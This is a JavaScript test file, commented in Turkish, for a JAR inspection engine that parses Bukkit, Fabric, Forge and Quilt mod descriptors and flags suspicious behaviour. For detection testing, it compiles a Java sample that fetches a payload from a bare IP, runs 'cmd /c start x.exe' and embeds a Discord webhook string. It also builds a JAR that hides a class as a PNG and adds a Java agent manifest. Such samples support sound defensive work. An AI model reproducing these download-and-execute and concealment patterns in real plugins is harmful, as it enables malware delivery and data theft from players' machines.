// Jar Inspector (src/engine/112-jarinspect.js): gerçek javac çıktısı + sentetik tanımlayıcılarla test. Kullanım: node tools/test/jarinspect.mjs
// javac yoksa bayt kodu denetimleri ATLANIR (tanımlayıcı/ZIP denetimleri yine çalışır).
import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path'; import { execFileSync } from 'node:child_process';
import { loadEngine } from './engine.mjs';
const E = loadEngine(); let bad = 0; const ok = (c, m) => { console.log((c ? 'OK   ' : 'FAIL ') + m); if (!c) bad++; };
const enc = (s) => new TextEncoder().encode(s); const ids = (r) => r.findings.map((f) => f.id);
const zip = async (files) => { const z = await E.mzWrite(files.map(([name, data]) => ({ name, data: typeof data === 'string' ? enc(data) : data }))); return z instanceof Uint8Array ? z : new Uint8Array(z.data || z); };
let r = await E.jarInspect(enc('merhaba'), 'a.jar'); ok(r.kind === 'notzip', 'ZIP olmayan dosya');
/* gerçek sınıflar */
let cls = null; const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'jar-'));
try {
  fs.mkdirSync(path.join(tmp, 'src/demo'), { recursive: true });
  fs.writeFileSync(path.join(tmp, 'src/demo/Main.java'), 'package demo;\npublic class Main { public static void main(String[] a) throws Exception { java.net.URL u = new java.net.URL("http://1.2.3.4/payload.bin"); java.io.InputStream in = u.openStream(); Runtime.getRuntime().exec("cmd /c start x.exe"); String h = "https://discord.com/api/webhooks/123456789/abcdef"; System.exit(0); } }\n');
  fs.writeFileSync(path.join(tmp, 'src/demo/Clean.java'), 'package demo;\npublic class Clean { public int add(int a, int b) { return a + b; } }\n');
  execFileSync('javac', ['--release', '8', '-nowarn', '-d', path.join(tmp, 'out'), path.join(tmp, 'src/demo/Main.java'), path.join(tmp, 'src/demo/Clean.java')], { stdio: 'ignore' });
  cls = { main: new Uint8Array(fs.readFileSync(path.join(tmp, 'out/demo/Main.class'))), clean: new Uint8Array(fs.readFileSync(path.join(tmp, 'out/demo/Clean.class'))) };
} catch (e) { console.log('ATLANDI javac yok/başarısız: ' + (e.message || e).split('\n')[0]); }
/* temiz Bukkit eklentisi */
const pyml = 'name: Demo\nversion: 1.2\nmain: demo.Clean\napi-version: 1.20\nauthor: yigit\ndepend: [Vault]\nsoftdepend:\n  - PlaceholderAPI\ncommands:\n  demo:\n    description: x\n  demo2:\n    description: y\npermissions:\n  demo.use:\n    default: true\n';
r = await E.jarInspect(await zip([['plugin.yml', pyml], ['demo/Clean.class', cls ? cls.clean : new Uint8Array([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 52, 0, 1])]]), 'demo.jar');
ok(r.kind === 'jar' && r.descriptors.length === 1, 'plugin.yml bulundu');
const d = r.descriptors[0]; ok(d.loader === 'bukkit' && d.id === 'Demo' && d.version === '1.2' && d.main === 'demo.Clean' && d.mc === '1.20', 'alanlar: ' + JSON.stringify([d.id, d.version, d.main, d.mc]));
ok(d.deps.some((x) => x.id === 'Vault' && x.type === 'zorunlu') && d.deps.some((x) => x.id === 'PlaceholderAPI' && x.type === 'isteğe bağlı'), 'bağımlılıklar: ' + d.deps.map((x) => x.id + ':' + x.type).join(','));
ok(d.commands.join() === 'demo,demo2', 'komutlar: ' + d.commands);
if (cls) { ok(!r.findings.some((f) => f.sev === 'high' || f.sev === 'med'), 'temiz eklentide orta/yüksek bulgu yok: ' + ids(r).join(',')); ok(r.javaMajor && r.javaMajor.javaMax === 8, 'Java sürümü 8'); }
/* Fabric / Forge / Quilt */
r = await E.jarInspect(await zip([['fabric.mod.json', JSON.stringify({ schemaVersion: 1, id: 'cool', version: '2.0', name: 'Cool', authors: ['a', { name: 'b' }], depends: { minecraft: '>=1.20', fabricloader: '*', 'fabric-api': '*' }, suggests: { modmenu: '*' }, entrypoints: { main: ['x.Y'] } })]]), 'f.jar');
const fd = r.descriptors[0]; ok(fd && fd.loader === 'fabric' && fd.id === 'cool' && fd.mc === '>=1.20' && fd.authors.join() === 'a,b', 'fabric.mod.json');
ok(fd.deps.some((x) => x.id === 'fabric-api') && !fd.deps.some((x) => x.id === 'fabricloader') && fd.deps.some((x) => x.id === 'modmenu' && x.type === 'önerilen'), 'fabric bağımlılıkları');
r = await E.jarInspect(await zip([['META-INF/mods.toml', 'modLoader="javafml"\nloaderVersion="[47,)"\n[[mods]]\nmodId="forgy"\nversion="1.0"\ndisplayName="Forgy"\nauthors="me"\ndescription="""\nuzun\naçıklama\n"""\n[[dependencies.forgy]]\nmodId="forge"\nmandatory=true\nversionRange="[47,)"\n[[dependencies.forgy]]\nmodId="minecraft"\nmandatory=true\nversionRange="[1.20.1]"\n[[dependencies.forgy]]\nmodId="jei"\nmandatory=false\nversionRange="[1,)"\n']]), 'g.jar');
const gd = r.descriptors[0]; ok(gd && gd.loader === 'forge' && gd.id === 'forgy' && gd.mc === '[1.20.1]' && gd.deps.length === 1 && gd.deps[0].id === 'jei' && gd.deps[0].type === 'isteğe bağlı', 'mods.toml: ' + JSON.stringify(gd && [gd.id, gd.mc, gd.deps]));
r = await E.jarInspect(await zip([['quilt.mod.json', JSON.stringify({ quilt_loader: { id: 'q', version: '1', metadata: { name: 'Q' }, depends: [{ id: 'minecraft', versions: '>=1.19' }, { id: 'qsl', versions: '*' }] } })]]), 'q.jar'); ok(r.descriptors[0] && r.descriptors[0].loader === 'quilt' && r.descriptors[0].deps[0].id === 'qsl', 'quilt.mod.json');
r = await E.jarInspect(await zip([['readme.txt', 'x']]), 'n.jar'); ok(ids(r).includes('jar_nodesc'), 'tanımlayıcı yok bulgusu');
r = await E.jarInspect(await zip([['plugin.yml', 'name: X\nmain: a.B\n']]), 'm.jar'); ok(ids(r).includes('jar_nomain'), 'ana sınıf eksik bulgusu');
/* şüpheli davranış */
if (cls) {
  r = await E.jarInspect(await zip([['plugin.yml', 'name: Bad\nmain: demo.Main\nversion: 1\n'], ['demo/Main.class', cls.main]]), 'bad.jar');
  ok(ids(r).includes('jar_api_exec'), 'Runtime.exec yakalandı: ' + ids(r).join(','));
  ok(ids(r).includes('jar_dlexec'), 'ağ+çalıştırma kalıbı (high)'); ok(ids(r).includes('jar_webhook'), 'Discord webhook dizesi'); ok(ids(r).includes('jar_ipurl'), 'çıplak IP bağlantısı'); ok(ids(r).includes('jar_shellstr'), 'cmd /c dizesi');
  ok(r.counts.high >= 2, 'yüksek sayısı ' + r.counts.high); ok(r.apis.some((a) => a.id === 'exec' && a.classes.includes('demo/Main')), 'API tablosu');
}
/* yapısal hileler */
r = await E.jarInspect(await zip([['plugin.yml', 'name: X\nmain: a.B\n'], ['assets/logo.png', new Uint8Array([0xca, 0xfe, 0xba, 0xbe, 0, 0, 0, 52, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0])], ['run.bat', '@echo off'], ['evil/x.jar', 'PK'], ['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\r\nPremain-Class: a.Agent\r\n']]), 'tr.jar');
ok(ids(r).includes('jar_hidclass'), 'sınıf png olarak gizlenmiş'); ok(ids(r).includes('jar_exefile'), '.bat dosyası'); ok(ids(r).includes('jar_nested'), 'beklenmedik jar'); ok(ids(r).includes('jar_agent'), 'Java agent');
/* StatScan puanı ayrıca alınır (0-100) */
const jb = await zip([['plugin.yml', pyml]]); const sc = await E.scanFile({ name: 'demo.jar', size: jb.length, data: jb }, { mode: 'normal' }); ok(typeof sc.score === 'number' && sc.score >= 0 && sc.score <= 100, 'StatScan puanı: ' + sc.score);
fs.rmSync(tmp, { recursive: true, force: true });
console.log(bad ? 'BAŞARISIZ ' + bad : 'TAMAM'); process.exit(bad ? 1 : 0);
